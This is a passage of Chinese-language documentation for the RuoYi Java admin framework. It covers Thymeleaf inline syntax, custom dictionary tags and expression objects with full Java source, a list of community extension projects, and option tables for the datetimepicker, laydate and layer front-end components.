 	<style th:inline="css">
 		.my-text{
 			color: [[${color}]]
 		}
 	</style>
 </div>

### 内联语法注释

 <script th:inline="javascript">

 	/*[+ test2
 	function test2{

 	}
 	+]*/

 	/*[- test3 */
 	function test3{

 	}
 	/* -]*/
 </script>

 <style th:inline="css">

 	/*[+ test2
 	.test2{
 		color: [[${color}]]
 	}
 	+]*/

 	/*[- test3 */
 	.test3{
 		color: [[${color}]]
 	}
 	/* -]*/
 </style>

### 内联语法序列化

 <script th:inline="javascript">
 	// javabean
 	var user = {"id":1,"name":"张三"};
 	//alert(user.name);
 	// list
 	var users = [{"id":1,"name":"张三"},{"id":2,"name":"李四"}];
 	//alert(users.length);
 	// map
 	var map = {"user1":{"id":1,"name":"张三"},"user2":{"id":1,"name":"李四"}};
 	//alert(map.user1.name);
 </script>

## 调用后台

后台代码

 @Service("dict")
 public class DictService
 {
 @Autowired
 private ISysDictTypeService dictTypeService;

 /**
 * 根据字典类型查询字典数据信息
 *
 * @param dictType 字典类型
 * @return 参数键值
 */
 public List<SysDictData> getType(String dictType)
 {
 return dictTypeService.selectDictDataByType(dictType);
 }
 }

### html方式调用后台

 <div>
 用户状态：<select name="status" th:with="type=${@dict.getType('sys_normal_disable')}">
 	<option value="">所有</option>
 	<option th:each="dict : ${type}" th:text="${dict.dictLabel}" th:value="${dict.dictValue}"></option>
 </select>
 </div>

### javascript方式调用后台

注意`script`需要添加`th:inline="javascript"`

 <script th:inline="javascript">
 	var datas = [[${@dict.getType('sys_normal_disable')}]];
 	// alert(datas[0].dictValue);
 </script>

## 自定义标签

在使用`Thymeleaf`模板引擎开发页面时，我们可以自定义一些通用的标签，来简化开发、降低代码量，下面我以开发中常见的下拉选为例，使用`Thymeleaf`自定义一个下拉选择字典数据的公共组件。

1、创建自定义标签构建类

 package com.ruoyi.framework.thymeleaf.processor;

 import java.util.ArrayList;
 import java.util.List;
 import org.thymeleaf.context.ITemplateContext;
 import org.thymeleaf.model.IModel;
 import org.thymeleaf.model.IModelFactory;
 import org.thymeleaf.model.IProcessableElementTag;
 import org.thymeleaf.processor.element.AbstractElementTagProcessor;
 import org.thymeleaf.processor.element.IElementTagStructureHandler;
 import org.thymeleaf.templatemode.TemplateMode;
 import org.unbescape.html.HtmlEscape;
 import com.ruoyi.common.core.domain.entity.SysDictData;
 import com.ruoyi.common.utils.StringUtils;
 import com.ruoyi.common.utils.spring.SpringUtils;
 import com.ruoyi.system.service.ISysDictTypeService;

 /**
 * 自定义标签<dict:select>实现下拉框
 *
 * @author ruoyi
 */
 public class SelectElementTagProcessor extends AbstractElementTagProcessor
 {
 private static final String TAG_NAME = "select";
 private static final int PRECEDENCE = 1000;
 private ISysDictTypeService dictService = SpringUtils.getBean(ISysDictTypeService.class);

 public SelectElementTagProcessor(final String dialectPrefix)
 {
 super(TemplateMode.HTML, // 处理thymeleaf 的模型
 dialectPrefix, // 标签前缀名
 TAG_NAME, // 标签属性名
 true, // Apply dialect prefix to tag name
 null, // No attribute name: will match by tag name
 false, // No prefix to be applied to attribute name
 PRECEDENCE); // Precedence (inside dialect's own precedence)
 }

 @Override
 protected void doProcess(final ITemplateContext context, final IProcessableElementTag tag,
 final IElementTagStructureHandler structureHandler)
 {
 // html空格占位符
 List<String> options = new ArrayList<>();

 // 获取相关属性值
 String classValue = tag.getAttributeValue("class");
 final String id = tag.getAttributeValue("id");
 final String name = tag.getAttributeValue("name");
 final String style = tag.getAttributeValue("style");
 final Boolean headerKey = Boolean.parseBoolean(tag.getAttributeValue("headerKey"));
 final String headerValue = tag.getAttributeValue("headerValue");
 final String dict = tag.getAttributeValue("dict");
 if (StringUtils.isNotEmpty(dict))
 {
 List<SysDictData> dictDatas = dictService.selectDictDataByType(dict);
 for (SysDictData dictData : dictDatas)
 {
 StringBuilder option = new StringBuilder();
 option.append("<option value=\"");
 option.append(dictData.getDictValue());
 option.append("\">");
 option.append(dictData.getDictLabel());
 option.append("</option>");
 options.add(option.toString());
 }

 if (headerKey != null && headerValue != null)
 {
 StringBuilder defaultOption = new StringBuilder();
 defaultOption.append("<option value=\"").append(headerKey).append("\"");
 defaultOption.append(">").append(headerValue).append("</option>");
 options.add(0, defaultOption.toString());
 }
 }

 // 创建模型
 final IModelFactory modelFactory = context.getModelFactory();
 final IModel model = modelFactory.createModel();
 model.add(modelFactory.createText("\n\t"));
 // 添加模型元素
 IProcessableElementTag openElementTag = modelFactory.createOpenElementTag("select", "class", classValue);
 if (StringUtils.isNotEmpty(id))
 {
 openElementTag = modelFactory.setAttribute(openElementTag, "id", id);
 }
 if (StringUtils.isNotEmpty(name))
 {
 openElementTag = modelFactory.setAttribute(openElementTag, "name", name);
 }
 if (StringUtils.isNotEmpty(style))
 {
 openElementTag = modelFactory.setAttribute(openElementTag, "style", style);
 }
 model.add(openElementTag);
 model.add(modelFactory.createText("\n\t\t"));
 model.add(modelFactory.createText(HtmlEscape.unescapeHtml(String.join("\n\t\t", options))));
 model.add(modelFactory.createText("\n\t"));
 model.add(modelFactory.createCloseElementTag("select"));
 // 替换页面标签
 structureHandler.replaceWith(model, false);
 }
 }

2、创建自定义标签注册类

 package com.ruoyi.framework.thymeleaf.dialect;

 import java.util.HashSet;
 import java.util.Set;
 import org.thymeleaf.dialect.AbstractProcessorDialect;
 import org.thymeleaf.processor.IProcessor;
 import org.thymeleaf.standard.StandardDialect;
 import com.ruoyi.framework.thymeleaf.processor.SelectElementTagProcessor;

 /**
 * 自定义字典标签
 *
 * @author ruoyi
 **/
 public class DictDialect extends AbstractProcessorDialect
 {

 /**
 * 定义方言名称
 */
 private static final String NAME = "Dict";

 /**
 * 定义方言属性
 */
 public static final String PREFIX = "dict";

 public DictDialect()
 {
 super(NAME, PREFIX, StandardDialect.PROCESSOR_PRECEDENCE);
 }

 @Override
 public Set<IProcessor> getProcessors(final String dialectPrefix)
 {
 final Set<IProcessor> processors = new HashSet<>();
 processors.add(new SelectElementTagProcessor(dialectPrefix));
 return processors;
 }
 }

3、模板引擎加入配置

 package com.ruoyi.framework.config;

 import java.util.Collection;
 import java.util.Collections;
 import org.springframework.beans.factory.annotation.Autowired;
 import org.springframework.context.annotation.Bean;
 import org.springframework.context.annotation.Configuration;
 import org.thymeleaf.dialect.IDialect;
 import org.thymeleaf.spring5.SpringTemplateEngine;
 import org.thymeleaf.templateresolver.ITemplateResolver;
 import com.ruoyi.framework.thymeleaf.dialect.DictDialect;

 /**
 * Thymeleaf配置.
 *
 * @author ruoyi
 */
 @Configuration
 public class ThymeleafConfig
 {
 @Autowired
 private Collection<ITemplateResolver> templateResolvers = Collections.emptySet();

 @Autowired(required = false)
 private Collection<IDialect> dialects = Collections.emptySet();

 @Bean
 public SpringTemplateEngine templateEngine()
 {
 SpringTemplateEngine engine = new SpringTemplateEngine();
 for (ITemplateResolver templateResolver : this.templateResolvers)
 {
 engine.addTemplateResolver(templateResolver);
 }
 for (IDialect dialect : this.dialects)
 {
 engine.addDialect(dialect);
 }
 engine.addDialect(new DictDialect());
 return engine;
 }
 }

4、使用自定义标签，其中`sys_normal_disable`为字典的类型。

 用户状态：<dict:select id="status" name="status" dict="sys_normal_disable" headerKey="*" headerValue="所有"></dict:select>

多模块在ruoyi-framework加入依赖

 <dependency>
 	<groupId>org.springframework.boot</groupId>
 	<artifactId>spring-boot-starter-thymeleaf</artifactId>
 </dependency>

## 自定义内置对象

`Thymeleaf`中提供了一些内置对象，并且在这些对象中提供了一些方法，方便我们来调用。获取这些对象，需要使用#对象名来引用。我们也可以自定义内置对象，下面使用`Thymeleaf`自定义时间工具内置对象。

1、实现`IExpressionObjectFactory`接口

 package com.ruoyi.framework.thymeleaf.object;

 import java.util.HashSet;
 import java.util.Set;
 import org.thymeleaf.context.IExpressionContext;
 import org.thymeleaf.expression.IExpressionObjectFactory;
 import com.ruoyi.common.utils.DateUtils;

 public class DateUtilsObjectFactory implements IExpressionObjectFactory
 {
 /**
 * 自定义内置对象名称
 */
 private static final String EXPRESSION_OBJECT_NAME = "dateUtils";

 /**
 * 返回表达式对象的名称
 */
 @Override
 public Set<String> getAllExpressionObjectNames()
 {
 Set<String> names = new HashSet<>();
 names.add(EXPRESSION_OBJECT_NAME);
 return names;
 }

 /**
 * 创建内置对象的应用的实例
 */
 @Override
 public Object buildObject(IExpressionContext context, String expressionObjectName)
 {
 if (EXPRESSION_OBJECT_NAME.equals(expressionObjectName))
 {
 return new DateUtils();
 }
 return null;
 }

 /**
 * 是否缓存该对象
 */
 @Override
 public boolean isCacheable(String expressionObjectName)
 {
 return false;
 }
 }

2、定义内置对象的表达式方言

 package com.ruoyi.framework.thymeleaf.object;

 import org.thymeleaf.dialect.IExpressionObjectDialect;
 import org.thymeleaf.expression.IExpressionObjectFactory;

 /**
 * 自定义的时间工具对象
 *
 * @author ruoyi
 */
 public class DateUtilsExpDialect implements IExpressionObjectDialect
 {
 @Override
 public String getName()
 {
 return "DateUtils Dialect";
 }

 @Override
 public IExpressionObjectFactory getExpressionObjectFactory()
 {
 return new DateUtilsObjectFactory();
 }
 }

3、内置对象添加到模板引擎配置

 public class ThymeleafConfig
 {
 ....

 @Bean
 public SpringTemplateEngine templateEngine()
 {
 ....
 engine.addDialect(new DateUtilsExpDialect());
 return engine;
 }
 }

4、使用自定义内置对象调用方法，其中`dateUtils`为`DateUtils.java`类。

 <span th:text="${#dateUtils.getDate()}"></span>
 <span th:text="${#dateUtils.dateTimeNow('yyyy-MM-dd HH:mm:ss')}"></span>

多模块在ruoyi-framework加入依赖

 <dependency>
 	<groupId>org.springframework.boot</groupId>
 	<artifactId>spring-boot-starter-thymeleaf</artifactId>
 </dependency>

## 获取后台域对象值

**request**

 request.setAttribute("requestParam", id);

 <p th:xxxx="${requestParam}"></p>

 var requestParam= '[[${requestParam}]]';

**session**

 session.setAttribute("sessionParam", id);

 <p th:xxxx="${session.sessionParam}"></p>

 var sessionParam = '[[${session.sessionParam}]]';

**application**

 application.setAttribute("applicationParam", id);

 <p th:xxxx="${application.applicationParam}"></p>

 var applicationParam = '[[${application.applicationParam}]]';

**spring/model**

 mmap.put("modelParam", id);

 <p th:xxxx="${modelParam}"></p>

 var modelParam = '[[${modelParam}]]';

提示

取值时，推荐使用单引号或双引号包裹，避免当值为null时，前台的语法错误，如：var param = ;

---

## 项目扩展

# **项目扩展**

## **后台扩展**

`项目扩展`用于收集来自基于[RuoYi](https://gitee.com/y_project/RuoYi)的插件集成或完整项目，由开发者自己维护。如果你有自己或喜欢的项目想出现在列表中，可以发送仓库地址到我的邮箱`346039442@qq.com`..

名称 | 说明 | 地址
---|---|---
RuoYi-Vue | RuoYi前后端分离版本 | https://github.com/yangzongzhuan/RuoYi-Vue
RuoYi-Cloud | RuoYi微服务版本 | https://github.com/yangzongzhuan/RuoYi-Cloud
RuoYi-fast | RuoYi单应用版本 | https://github.com/yangzongzhuan/RuoYi-fast
RuoYi-Oracle | RuoYi多模块Oracle版本 | https://github.com/yangzongzhuan/RuoYi-Oracle
RuoYi-gzizi | RuoYi多模块SQLServer版本 | https://gitee.com/Sxile/RuoYi-Sqlserver
RuoYi-zbbtest | RuoYi多模块PostgreSQL版本 | https://gitee.com/zbbtest/Ruoyi-PostgreSQL
RuoYi-zhangmrit | 集成通用Mapper OSS模块 JWT 多数据源切面 | https://gitee.com/zhangmrit/RuoYi
RuoYi-cloud | 集成SpringCloud，ant-design-vue、token、redis | https://gitee.com/zhangmrit/ruoyi-cloud
RuoYi-Process | 集成Activiti 6.x工作流版本 | https://gitee.com/calvinhwang123/RuoYi-Process
RuoYi-plus | 集成SpringCloud，config配置中心，使用tk.mybatis、lombok | https://gitee.com/aimeng2017/RuoYi-plus/tree/master
RuoYi-cms | 内容管理系统（包括博客+爬虫+管理后台） | https://gitee.com/markbro/ruoyi-plus
RuoYi-blog | 基于RuoYi开发的博客系统 | https://gitee.com/GiteeKey/ruoyi-blog
RuoYi-ZhiGeCms | 内容管理系统（集成邮件,Redis,Solr,淘宝客等） | https://gitee.com/Getawy/zhige
RuoYi-liuwy | 内容管理系统（集成Activiti5,文件管理器等） | https://gitee.com/liuwy_dlsdys/zhglxt
RuoYi-wms | deer-wms自动化立体仓库原料库系统 | https://gitee.com/GuoJingXun/deer-wms-2
RuoYi-house | 基于RuoYi+uniapp开发的租赁平台 | https://gitee.com/cookieBoy/house
RuoYi-uniapp-wx | 基于RuoYi+uniapp的微信小程序 | https://gitee.com/rahman/abu-coder-ruoyi-uniapp-wx
RuoYi-windpower | 基于RuoYi风电场监控项目 | https://gitee.com/zhangweijrdhcc/windpower
RuoYi-erp | 基于RuoYi进销存管理系统 | https://gitee.com/tanzhi/hxERP
RuoYi-radius | 基于RuoYi路由WIFI认证框架 | https://gitee.com/panweilei/ruoyi-radius
RuoYi-comic | 漫画网站响应式 集成redis+七牛云存储图片 | https://gitee.com/far-east-bureau/comic
RuoYi-seagull | 测试平台系统（接口自动化、WEB UI自动化、APP自动化） | https://gitee.com/seagull1985/LuckyFrameWeb
RuoYi-HtxkEmsm | 高校教学综合平台 | https://github.com/hongmaple/HtxkEmsm
RuoYi-hp | 教学教务管理系统 | https://gitee.com/wang2834557/hp-jx
RuoYi-snow | 集成钉钉与flowable（一体化人事流程系统） | https://gitee.com/qimingjin/snow
RuoYi-badcat | 集成MybatisPlus与Activiti+Bpmnjs、表单编辑器 | https://gitee.com/study_badcat/ry_mp_activiti
RuoYi-EasyUI | 集成EasyUI前端 | https://gitee.com/yanxiuhair/yanxiuhair
RuoYi-zhaojin | jfinal版本（mysql/oralce） | https://gitee.com/RemoteControl/BB
RuoYi-Net | 基于RuoYi开发.Net语言版本 | https://github.com/liukuo362573/YiShaAdmin
RuoYi-Net-Cms | 基于RuoYi开发.Net语言Cms版本 | https://github.com/aprilyush/EasyCMS
RuoYi-Go | 基于RuoYi开发Go语言版本 | https://gitee.com/yunjieg/yjgo
RuoYi-Go | 基于RuoYi开发Go语言版本 | https://gitee.com/lostad/ruoyi-go
RuoYi-laravel | 基于RuoYi开发laravel语言版本 | https://gitee.com/b5net/b5-laravel-cmf
RuoYi-ES | 集成ElasticSearch搜索引擎、RabbitMQ消息中间件 | https://gitee.com/J-LJJ/RuoYi-ES
RuoYi-JFlow | JFlow工作流项目集成案例_Java开源项目 RuoYi v4.1.0 | https://gitee.com/kikock/RuoYi-JFlow
RuoYi-db2 | 集成db2数据库 | https://gitee.com/liao_ru_qi/rouyi-db2
RuoYi-yangzhengze | 集成activiti工作流 | https://gitee.com/yangzhengze/RuoYi/tree/dev2
RuoYi-kbsmdd | 集成微信扫码点餐系统 | https://gitee.com/china-bin/RuoYi-kbsmdd
RuoYi-media | 基于RuoYi开发媒资管理系统 | https://gitee.com/trs_sjz/zy-media
RuoYi-AppApi | 基于RuoYi开发app服务端接口 | https://gitee.com/xww520/RuoYi-AppApi
RuoYi-pcb-erp | 基于RuoYi开发pcb行业ERP系统 | https://gitee.com/xww520/pcb-erp
RuoYi-davidzhe | 集成微信小程序（婚礼邀请函） | https://gitee.com/davidzhe/wedding-invitation-
RuoYi-NutzSite | 集成CMS、支付宝、微信公众平台、阿里云、高德、七牛云 | https://gitee.com/TomYule/NutzSite.git
RuoYi-silence | 集成了lombok和微信公众号开发的基础框架 | https://github.com/Thinkingcao/silence-boot
RuoYi-RxJob | 集成任务调度平台xxl-job支持多用户、多项目组管理 | https://gitee.com/haohandongku/RxJob
RuoYi-NTL | 主键改为UUID。同时支持Mysql、Oracle多种数据源 | https://gitee.com/NTL-life/ruoyi
RuoYi-dongcs | 集成了keycloak sso功能 | https://gitee.com/dongcs0126/RuoYi
RuoYi-okr | 实现了okr功能 | https://gitee.com/cierqiu/royi_okr
RuoYi-lwslws | 增加Mina 用户和部门导入 定时备份mysql数据库 邮件发送 | https://gitee.com/lwslws/ry_New
RuoYi-baha | RuoYi单应用Oracle版本 | https://gitee.com/baha/RuoYi-fast-Oracle
RuoYi-duzunwu512 | Redis实现Session共享多模块（支持Cacheable缓存） | https://gitee.com/duzunwu512/RuoYi
RuoYi-panda | 集成redis-shiro 百度对象存储 JWT openApi 无xml注解 | https://gitee.com/happy-panda/RuoYi
RuoYi-rycodes | 去除mybatis修改成Spring JDBCTemplate | https://gitee.com/rycodes/ruoyi
RuoYi-crown | 将maven改造为gradle、mybatis更换为mybatis puls | https://github.com/Caratacus/Crown
RuoYi-dameng | 集成达梦数据库 | https://gitee.com/freetalent/ruoyi-dameng
RuoYi-kingbase | 集成人大金仓数据库 | https://gitee.com/linux-user/ruoyi-kingbase
RuoYi-sqlite | 集成sqlite数据库 | https://gitee.com/shuizhimeng/ruo-yi-fast-sqlite
RuoYi-beetlsql | beetlsql版本 | https://gitee.com/iehyou/ruoyi-beetlsql
RuoYi-iterking | 模板引擎改为Beetl | https://gitee.com/tanba/RuoYi-Beetl
RuoYi-rocketmq | 集成rocketmq控制台 | https://github.com/472732787/RuoYi/tree/ruoyi-rocketmq
RuoYi-cas | 集成了cas5.3 | https://gitee.com/liupsh/ruoyi-cas
RuoYi-gradle | 将maven改造为gradle管理项目 | https://gitee.com/cacoota/RuoYi
RuoYi-saas | 增加mybatis-plus、扩展为SAAS平台，支持多租户管理 | https://gitee.com/jinzheyi/yubb-saas
RuoYi-saas | 增加消息中间件、扩展为SAAS平台，支持多租户管理 | https://gitee.com/zhangqiangBUG/hello-ruoyi-saas
RuoYi-shiro-redis | 集成shiro-redis实现Redis集群会话管理（提取码：9cy7） | https://pan.baidu.com/s/14fcCNqHlFTrJlH05s0P8uA
RuoYi-sharding-jdbc | 集成sharding-jdbc实现分库分表（提取码：yapx） | https://pan.baidu.com/s/1qT__oI3oLfI77Dnj76-iIQ
RuoYi-JustAuth | 集成JustAuth实现第三方授权登录（提取码：yyxi） | https://pan.baidu.com/s/1hl_VCJpxG5jFU2lNMG08Yw
RuoYi-jwt | 集成Jwt实现权限登录授权访问（提取码：dss9） | https://pan.baidu.com/s/1PCUqenL2JhAR2dIKtCwD1Q
RuoYi-app-jwt | 集成jwt单独模块认证授权访问（提取码：4syh） | https://pan.baidu.com/s/1_n6UTVOuqXgJ8JM7QkGzZQ
RuoYi-app-redis | 集成redis实现权限登录授权访问（提取码：5bp9） | https://pan.baidu.com/s/1Q3ohzYDMi9TT0W1f3Qw8RQ
RuoYi-aj-captcha | 集成了aj-captcha登录注册滑块验证（提取码：iki2） | https://pan.baidu.com/s/14L6gW2g8iUV9yUAe9OHkJQ
RuoYi-atomikos | 多模块分布式事务atomikos-mysql+mysql（提取码：5juq） | https://pan.baidu.com/s/1CXXebEIOB1rY5_gLxZat6A
RuoYi-mybatisplus | 集成mybatisplus实现mybatis增强（提取码：r4ve） | https://pan.baidu.com/s/1y0qNjJUzelxG2MD4vHaWfA
RuoYi-fast-atomikos | 单应用分布式事务atomikos-mysql+oracle（提取码：cq6a） | https://pan.baidu.com/s/1s290OyoCcZlBzwlGrMRJdQ
RuoYi-fast-atomikos | 单应用分布式事务atomikos-mysql+sqlserver | https://gitee.com/oldx/ruo-yi-fast
RuoYi-jsencrypt | 集成jsencrypt实现密码加密传输方式（提取码：qmxi） | https://pan.baidu.com/s/1p5CGTI74sfklX0K-XMy9gw
RuoYi-ueditor | 集成ueditor实现富文本编辑器增强（提取码：qiuf） | https://pan.baidu.com/s/1uXYkWLyLrlbA7vxv-u8iDw
RuoYi-cas | 集成cas实现单点登录认证（提取码：jwf8） | https://pan.baidu.com/s/1s4POHLLqtus15IzVoLhF2A
RuoYi-quyj | Mybatis-Plus多模块，基于RuoYi4.0进行修改 | https://gitee.com/clazz/Ruoyi4.0
RuoYi-theodo | Mybatis-Plus多模块，基于RuoYi4.0进行修改 | https://gitee.com/theodo/jeefast2.0
RuoYi-sushengbuyu | Mybatis-Plus多模块 Lombok插件（支持代码生成） | https://gitee.com/sushengbuyu/RuoYi
RuoYi-fast-mybatis-plus | Mybatis-Plus单应用（支持代码生成） | https://gitee.com/easy__/RuoYi-fast.git
RuoYi-depending-mp | Mybatis-Plus多模块（支持代码生成） | https://gitee.com/dotstable/depending_on_the_framework
RuoYi-sky | 安全框架Shiro更换为Spring Secutity | https://gitee.com/qiu-qian/sky
RuoYi-file | 新增文件上传修改预览（提取码：cs12） | https://pan.baidu.com/s/1wl0zCMvY6C4R3vRnYAJqgQ
RuoYi-yuejiu | 动态数据源(从数据中查询并动态创建数据源) | https://gitee.com/yuejiu/RuoYi
RuoYi-yiran | 集成支付、订单、对账、清算、账户管理等功能 | https://github.com/lsl08/yiran
RuoYi-zouyi | Redis实现Session共享单应用（提取码：erft） | https://pan.baidu.com/s/13QFqhcLRIpQhnhRivAgomg
RuoYi-3.1-activiti | RuoYi多模块工作流版本 | https://pan.baidu.com/s/1Omj6GSB7j4xY6H_nfiNHPA
RuoYi-mybatis-plus | Mybatis-Plus多模块（支持代码生成） | https://pan.baidu.com/s/17ZrAuqJMuGkkSwjkNvVHsA
RuoYi-3.2-redis | RuoYi多模块Redis实现Session的共享（提取码：rz7c） | https://pan.baidu.com/s/1tPRlL3dLy82qWDYFps4cwg
RuoYi-qiqiim | RuoYi-fast 与qiqiim layim 的整合项目 | https://gitee.com/wenhaofan/RuoYi-qiqiim
RuoYi-layui | 集成layui主题、MybatisPlus、代码生成改造 | https://github.com/kongshanxuelin/ruoyiplus
RuoYi-chenzz | Layui版本的RuoYi管理系统 | https://gitee.com/chenzz/RuoYi-fast/tree/ver-layui
RuoYi-flying | Layui版本的RuoYi管理系统 | https://gitee.com/flying_stars/ruoyi-layui
RuoYi-shop | 供货商城系统（包括小程序+API+管理后台） | https://gitee.com/guchengwuyue/supplierShop
RuoYi-zhangmrit | 归属地整合纯真、百度、离线文件ip2region | https://gitee.com/zhangmrit/ruoyi-ip2region
RuoYi-print | 集成Lodop打印插件，实现自定义打印模板 | https://gitee.com/xgqx89/ruoyi-print
RuoYi-code-generator | 若依独立代码生成工具，无需依赖服务器 | https://gitee.com/lpf_project/code-generator
RuoYi-fastbuild-factory | 若依框架包名修改器 | https://gitee.com/yinm/fastbuild-factory
RuoYi-common-tools | 若依框架包名修改器 | https://gitee.com/lpf_project/common-tools

## **前台扩展**

名称 | 说明 | 地址
---|---|---
Hplus | Hplus（4.1.0后台主题UI框架） | https://pan.baidu.com/s/1cpDPD39OjF7IVSmPrmE_oA
inspinia | inspinia（2.7.1后台主题UI框架汉化版） | https://pan.baidu.com/s/1KI4UPf0DFRs0dZW49-05fQ （提取码: nmju）
inspinia | inspinia（2.8后台主题bootstrap4.1） | https://pan.baidu.com/s/1wUR7GmjEfe8NsQJ5geaQbw
Distpicker | Distpicker（v2.0.4省市联动三级下拉框） | https://pan.baidu.com/s/1kGCWkUx7nsikcKt8oXj4gQ

---

# 组件文档

## bootstrap-datetimepicker

 * 基于`bootstrap`的一款时间插件[bootstrap-datetimepicker](https://github.com/smalot/bootstrap-datetimepicker)，已经做了汉化处理。

代码演示参考 若依系统 → 实例演示 → 表单元素 → 日期与时间 `form/datetime.html`（项目使用需要引入css和js）

1、<th:block th:include="include :: datetimepicker-css" />
2、<th:block th:include="include :: datetimepicker-js" />

属性 | 默认值 | 描述 | 备注
---|---|---|---
format | mm/dd/yyyy | 日期格式 | 任意时间日期格式组合搭配，满足不同需求 yyyy mm dd hh ii ss
weekStart | 0 | 一周从哪一天开始 | 0（星期日）到6（星期六）
startDate | 无 | 开始时间 | 可以选择的最早日期，将禁用所有较早日期
endDate | 无 | 结束时间 | 可以选择的最晚日期，所有较迟的日期都将被禁用
daysOfWeekDisabled | [] | 每周禁用一天 |
autoclose | false | 当选择一个日期之后是否立即关闭此日期时间选择器。 |
startView | 2 | 日期时间选择器打开之后首先显示的视图 | 0 小时 1 天 2 月 3 年 4 十年
minView | 0 | 日期时间选择器所能够提供的最精确的时间选择视图 | 0 小时 1 天 2 月 3 年 4 十年
maxView | 4 | 日期时间选择器最高能展示的选择范围视图 | 0 小时 1 天 2 月 3 年 4 十年
todayBtn | false | 是否显示当前日期（今天）按钮 |
todayHighlight | false | 是否高亮当前日期 |
keyboardNavigation | true | 是否启用键盘方向键选择改变日期 |
language | en | 语言 | zh-cn 中文 en 英文
forceParse | true | 强制解析 | 当选择器关闭的时候，是否强制解析输入框中的值
minuteStep | 5 | 分钟选择视图，每5分钟一个间隔选择 | 只有minView设置 支持分钟，才能看到
pickerReferer | default | | 没有特殊要求，无序设置
pickerPosition | bottom-right | 时间选择器窗口的位置 | bottom-left左下 bottom-right右下 top-left左上 top-right左下
viewSelect | 取minView的值 | 视图选择 | decade year month day hour
showMeridian | false | 是否为日视图和小时视图启用子午线视图 |
initialDate | new Date() | 初始日期。 | 默认是现在，您可以指定昨天或今天……

## laydate

 * 基于`layui`的一款时间插件[laydate](https://www.layui.com/laydate)

代码演示参考 若依系统 → 实例演示 → 表单元素 → 日期与时间 `form/datetime.html`

属性 | 默认值 | 描述 | 备注
---|---|---|---
elem | 无 | 绑定元素 | 必填项，用于绑定执行日期渲染的元素，值一般为选择器，或DOM对象
type | date | 控件选择类型 | 用于单独提供不同的选择器类型 year年 month年月 date年月日 time时分秒 datetime年月日时分秒
range | false | 开启左右面板范围选择 | 如果设置 true，将默认采用 “ - ” 分割。 你也可以直接设置 分割字符 range: '~'
format | yyyy-MM-dd | 自定义格式 | 通过日期时间各自的格式符和长度，来设定一个你所需要的日期格式
value | new Date() | 初始值 | 支持传入符合format参数设定的日期格式字符，或者 new Date()
isInitValue | true | 初始值填充 | 用于控制是否自动向元素填充初始值（需配合 value 参数使用）
min | 1900-1-1 | 最小范围内的日期时间值 | 设定最小日期或时间值，不在范围内的将不可选中
max | 2099-12-31 | 最大范围内的日期时间值 | 设定最大日期或时间值，不在范围内的将不可选中
trigger | focus | 自定义弹出控件的事件 | 如果绑定的元素非输入框，则默认事件为：click
show | false | 默认显示 | 则控件默认显示在绑定元素的区域。通常用于外部事件调用控件
position | absolute | 定位方式 | 用于设定控件的定位方式，有以下三种可选值 abolute绝对定位 fixed固定定位 static静态定位
zIndex | 66666666 | 层叠顺序 | 一般用于解决与其它元素的互相被遮掩的问题。如果 position 参数设为 static 时，该参数无效
showBottom | true | 是否显示底部栏 | 如果设置 false，将不会显示控件的底部栏区域
btns | ['clear', 'now', 'confirm'] | 工具按钮 | 右下角显示的按钮，会按照数组顺序排列，内置可识别的值有：clear、now、confirm
lang | cn | 语言 | 两种语言版本：cn（中文版）、en（国际版，即英文版）
theme | default | 主题 | 内置了多种主题，theme的可选值有：default（默认简约）、molv（墨绿背景）、#颜色值（自定义颜色背景）、grid（格子主题）
calendar | false | 是否显示公历节日 | 内置了一些我国通用的公历重要节日，通过设置 true 来开启。国际版不会显示。
mark | 无 | 标注重要日子 | calendar 参数所代表的公历节日更多情况下是一个摆设。因此，我们还需要自定义标注重要日子，比如结婚纪念日 日程等

## layer

[layer](https://layer.layui.com/)是一款web弹层组

代码演示参考 若依系统 → 实例演示 → 表单元素 → 日期与时间 `modal/layer.html`

属性 | 默认值 | 描述 | 备注
---|---|---|---
type | 0 | 基本层类型 | layer提供了5种层类型。可传入的值有：0（信息框，默认）1（页面层）2（iframe层）3（加载层）4（tips层）。 若你采用layer.open({type: 1})方式调用，则type为必填项（信息框除外）
title | '信息' | 标题 | title支持三种类型的值，若你传入的是普通的字符串，那么只会改变标题文本；若你还需要自定义标题区域样式，那么你可以title: ['文本', 'font-size:18px;']，如果你不想显示标题栏，你可以title: false
content | '' | 内容 | content可传入的值是灵活多变的，不仅可以传入普通的html内容，还可以指定DOM，更可以随着type的不同而不同。
skin | '' | 样式类名 | skin不仅允许你传入layer内置的样式class名，还可以传入您自定义的class名。意味着你可以借助skin轻松完成不同的风格定制。目前layer内置的skin有：layui-layer-lan layui-layer-molv
area | 'auto' | 宽高 | 在默认状态下，layer是宽高都自适应的，但当你只想定义宽度时，你可以area: '500px'，高度仍然是自适应的。当你宽高都要定义时，你可以area: ['500px', '300px']
offset | 垂直水平居中 | 坐标 | offset默认情况下不用设置。但如果你不想垂直水平居中 offset: ['100px', '50px']同时定义top、left坐标
icon | -1（信息框） | 图标 | 息框默认不显示图标。当你想显示图标时，默认皮肤可以传入0-6如果是加载层，可以传入0-2
btn | '确认' | 按钮 | 信息框模式时，btn默认是一个确认按钮，其它层类型则默认不显示，加载层和tips层则无效。当您只想自定义一个按钮时，你可以btn: '我知道了'，当你要定义两个按钮时，你可以btn: ['yes', 'no']。
btnAlign | r | 按钮排列 | 你可以快捷定义按钮的排列位置，btnAlign的默认值为r，即右对齐。btnAlign: 'l' 按钮左对齐 btnAlign: 'c' 按钮居中对齐 btnAlign: 'r' 按钮右对齐。默认值，不用设置
closeBtn | 1 | 关闭按钮 | layer提供了两种风格的关闭按钮，可通过配置1和2来展示，如果不显示，则closeBtn: 0
shade | 0.3 | 遮罩 | 即弹层外区域。默认是0.3透明度的黑色背景（'#000'）。如果你想定义别的颜色，可以shade: [0.8, '#393D49']；如果你不想显示遮罩，可以shade: 0
shadeClose | false | 是否点击遮罩关闭 | 如果你的shade是存在的，那么你可以设定shadeClose来控制点击弹层外区域关闭。
time | 0 | 自动关闭所需毫秒 | 默认不会自动关闭。当你想自动关闭时，可以time: 5000，即代表5秒后自动关闭，注意单位是毫秒（1秒=1000毫秒）
id | '' | 用于控制弹层唯一标识 | 设置该值后，不管是什么类型的层，都只允许同时弹出一个。一般用于页面层和iframe层模式
anim | 0 | 弹出动画 | 目前anim可支持的动画类型有0-6 如果不想显示动画，设置 anim: -1 即可。（0平滑放大）（1从上掉落） （2从最底部往上滑入）（3从左滑入）（4从左翻滚） （5渐显）（6抖动）
isOutAnim | true | 关闭动画 | 默认情况下，关闭层时会有一个过度动画。如果你不想开启，设置 isOutAnim: false 即可
